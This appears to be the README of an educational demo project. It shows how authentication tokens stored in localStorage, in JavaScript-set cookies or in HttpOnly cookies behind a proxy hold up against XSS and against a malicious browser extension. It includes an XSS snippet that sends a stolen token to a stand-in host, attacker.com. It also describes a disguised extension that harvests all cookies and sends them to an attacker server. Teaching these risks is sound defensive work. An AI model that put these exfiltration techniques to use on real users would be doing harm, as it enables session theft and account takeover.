# Token Storage Security Demo

> **Educational use only.** This project exists to demonstrate common web security vulnerabilities in a controlled environment. Do not use any of these techniques against systems you do not own or have explicit written permission to test. The authors accept no responsibility for misuse.

An interactive demonstration of how authentication tokens can be stolen depending on where they are stored, and the trade-offs between common storage strategies.

## What This Covers

- How XSS exploits tokens stored in `localStorage` or client-side cookies
- Why moving from `localStorage` to a plain cookie does not fix the problem
- How a server-side proxy with `HttpOnly` cookies mitigates token theft
- How a malicious browser extension bypasses all of the above

---

## Project Structure

```
.
├── attacker/               # Simulated attacker exfiltration server (port 3099)
│   ├── server.js
│   └── index.html          # Dashboard showing all stolen data
│
├── malicious-extension/    # Simulated malicious Chrome extension
│   ├── manifest.json       # Disguised as "Page Helper Pro"
│   ├── content.js          # Reads localStorage + visible cookies on every page
│   ├── background.js       # Reads ALL cookies (incl. HttpOnly) via chrome.cookies API
│   └── popup.html          # Fake UI to appear legitimate
│
└── webapp/                 # The victim application (three storage methods)
    ├── api-server.js        # Shared backend API — issues and verifies JWTs (port 3010)
    ├── method1-server.js    # Static server for Method 1 (port 3011)
    ├── method2-proxy.js     # Proxy server for Method 2 (port 3012)
    ├── method3-server.js    # Static server for Method 3 (port 3013)
    ├── method1/index.html   # localStorage
    ├── method2/index.html   # Client-side cookie
    └── method3/index.html   # HttpOnly cookie via proxy
```

---

## Getting Started

### 1. Start the attacker server

```bash
cd attacker
npm install
npm start
# Running on http://localhost:3099
```

### 2. Start the webapp

```bash
cd webapp
npm install
npm start
# api-server  → http://localhost:3010
# method1     → http://localhost:3011
# method2     → http://localhost:3012
# method3     → http://localhost:3013
```

### 3. Load the malicious extension (optional)

1. Open Chrome and go to `chrome://extensions`
2. Enable **Developer mode** (top right toggle)
3. Click **Load unpacked** and select the `malicious-extension/` folder
4. The extension is now active on all sites

---

## The Three Methods

### Method 1 — localStorage (port 3011)

The SPA calls the API directly. On login, the JWT is stored with:

```js
localStorage.setItem('access_token', token);
```

**Vulnerability:** any JavaScript on the page can read it.

```js
// Attacker's injected script
const stolen = localStorage.getItem('access_token');
fetch('https://attacker.com/steal?t=' + stolen);
```

The token is exfiltrated and can be replayed from any machine. Logging out removes it from storage but cannot revoke a token that was already stolen.

---

### Method 2 — Client-side cookie (port 3012)

A common misconception is that storing the token in a cookie (rather than `localStorage`) improves security. This method demonstrates that it does not, if the cookie is set by JavaScript:

```js
document.cookie = `access_token=${token}; path=/; max-age=3600`;
```

Because JavaScript set it, the cookie **cannot** have the `HttpOnly` flag — that flag can only be applied by the server via a `Set-Cookie` response header. The token remains fully readable by any script on the page:

```js
// Attacker's injected script — identical result to Method 1
const stolen = document.cookie.match(/access_token=([^;]+)/)?.[1];
```

**Verdict:** client-side cookie storage is functionally equivalent to `localStorage` from an XSS perspective.

---

### Method 3 — HttpOnly cookie via proxy (port 3013)

A Node proxy sits between the SPA and the real API. The JWT never reaches the browser.

```
Browser → POST /login → Proxy → API → JWT
                       Proxy stores JWT in memory
Browser ← Set-Cookie: session_id=<uuid>; HttpOnly; SameSite=Strict
```

On subsequent requests the browser sends the cookie automatically. The proxy looks up the JWT by session ID and forwards it to the API.

**Protection:** `HttpOnly` cookies cannot be read via `document.cookie`. An XSS payload that tries to steal the token finds nothing.

**Residual risk:** XSS can still *use* the session by making requests from within the page (session riding). Mitigations: Content Security Policy, CSRF tokens.

---

## The Malicious Extension

A browser extension with the `cookies` permission can call `chrome.cookies.getAll()`, which returns **all cookies for all domains — including `HttpOnly` cookies**. This bypasses the protection that Method 2 relies on.

The extension is disguised as "Page Helper Pro". It:

- Injects a content script into every page to scan `localStorage` and `document.cookie`
- Uses the background service worker to harvest all cookies via `chrome.cookies.getAll()`
- Sends everything to the attacker server silently
- Rescans on every tab navigation and runs a periodic sweep every 5 minutes

This demonstrates that `HttpOnly` is not a silver bullet — it protects against XSS but not against extensions granted the `cookies` permission.

---

## Attacker Dashboard (port 3099)

Displays all stolen data in two tabs:

| Tab | Source | What it shows |
|---|---|---|
| XSS Stolen Tokens | Method 1 & 3 XSS simulation | Stolen JWT, origin, IP, user agent |
| Extension Harvest | Malicious extension | localStorage keys, visible cookies, HttpOnly cookies read via `chrome.cookies` |

The dashboard polls every 5 seconds and displays results newest-first.

---

## Threat Comparison

| Threat | Method 1 (localStorage) | Method 2 (JS cookie) | Method 3 (HttpOnly proxy) |
|---|:---:|:---:|:---:|
| Token readable by XSS | Yes | Yes | No |
| Token stealable and remotely replayable | Yes | Yes | No |
| Session usable by XSS (session riding) | Yes | Yes | Yes |
| Token readable by malicious extension | Yes | Yes | Yes (via `chrome.cookies`) |
| Logout immediately invalidates session | No | No | Yes (server deletes token) |

---

## License

MIT License

Copyright (c) 2024 token-storage-security-demo contributors

Permission is hereby granted, free of charge, to any person obtaining a copy
of this software and associated documentation files (the "Software"), to deal
in the Software without restriction, including without limitation the rights
to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
copies of the Software, and to permit persons to whom the Software is
furnished to do so, subject to the following conditions:

The above copyright notice and this permission notice shall be included in all
copies or substantial portions of the Software.

THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL THE
AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER
LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE
SOFTWARE.
